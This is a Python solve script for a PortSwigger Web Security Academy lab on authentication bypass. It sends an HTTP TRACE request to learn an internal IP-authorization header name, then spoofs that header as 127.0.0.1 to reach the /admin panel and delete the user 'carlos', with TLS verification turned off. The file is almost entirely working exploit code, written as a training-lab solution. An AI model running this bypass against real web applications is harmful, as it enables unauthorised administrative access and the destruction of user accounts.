#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Authentication bypass via information disclosure.

Uses TRACE to discover the internal IP header, then deletes carlos by
spoofing the header with 127.0.0.1.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def discover_header(lab_host: str) -> str:
    resp = requests.request("TRACE", f"https://{lab_host}/", verify=False)
    match = re.search(r'(X-[A-Za-z-]+Authorization)', resp.text)
    return match.group(1) if match else "X-Custom-IP-Authorization"


def exploit(lab_host: str) -> None:
    print("[*] Sending TRACE to discover internal header...")
    header_name = discover_header(lab_host)
    print(f"[+] Found header: {header_name}")

    headers = {header_name: "127.0.0.1"}

    resp = requests.get(f"https://{lab_host}/admin", headers=headers, verify=False)
    print(f"[*] /admin response: {resp.status_code}")

    resp = requests.get(
        f"https://{lab_host}/admin/delete?username=carlos",
        headers=headers,
        verify=False,
    )
    print(f"[*] Delete carlos response: {resp.status_code}")
    if resp.status_code in (200, 302):
        print("[+] Carlos deleted — lab solved.")
    else:
        print(f"[-] Unexpected response: {resp.text[:200]}")


def main():
    parser = argparse.ArgumentParser(
        description="Auth bypass via TRACE-disclosed IP header"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    exploit(args.lab_host)


if __name__ == "__main__":
    main()
